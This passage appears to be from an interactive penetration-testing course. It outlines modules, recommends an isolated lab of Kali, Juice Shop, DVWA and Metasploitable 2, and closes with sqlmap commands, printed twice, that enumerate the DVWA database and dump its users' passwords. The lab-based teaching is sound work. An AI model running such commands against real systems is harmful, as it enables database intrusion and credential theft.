Reflected, stored, DOM-based
08
File Upload

MIME, extensions, storage, execution
09
Other web vulnerabilities

IDOR, SSRF, LFI, XXE, SSTI, CSRF
10
Metasploit

Modules, scanners, exploits, payload concepts
11
Shell and post-exploitation

Lab sessions, permissions, system enumeration
12
Professional VAPT reporting

PTES, CVSS, screenshots, remediation
10. Set up your practice environment
I recommend three separate environments:
Kali Linux

Attacker machine and tools.
OWASP Juice Shop

Web security practice.
DVWA

SQLi, XSS, file upload and command injection.
Metasploitable 2

Service exploitation and shell practice.
Keep the vulnerable machines isolated in a VirtualBox host-only network. Don't expose their services to the public internet.

My recommendation: Use Juice Shop for web testing, DVWA for learning individual vulnerabilities, and Metasploitable 2 for Metasploit and shell exercises.
Let's begin Module 1
I want to teach you interactively, one vulnerability at a time. For each module, I'll provide:
- What the vulnerability means.
- How to identify an attack surface.
- Which Burp tab to use.
- Exact lab request and test values.
- Where to paste each value.
- How to interpret the response.
- How to confirm the vulnerability.
- How to document screenshots and findings.
- How to fix the vulnerability.
One question before we start: Have you installed DVWA on your Kali/VirtualBox environment, or do you currently have only OWASP Juice Shop?





# 1. List databases
sudo sqlmap -r request --dbs

# 2. List tables
sudo sqlmap -r request -D dvwa --tables

# 3. List columns
sudo sqlmap -r request -D dvwa -T users --columns

# 4. Dump selected columns from lab table
sudo sqlmap -r request -D dvwa -T users -C user,password --dump


# 1. List databases
sudo sqlmap -r request --dbs

# 2. List tables
sudo sqlmap -r request -D dvwa --tables

# 3. List columns
sudo sqlmap -r request -D dvwa -T users --columns

# 4. Dump selected columns from lab table
sudo sqlmap -r request -D dvwa -T users -C user,password --dump
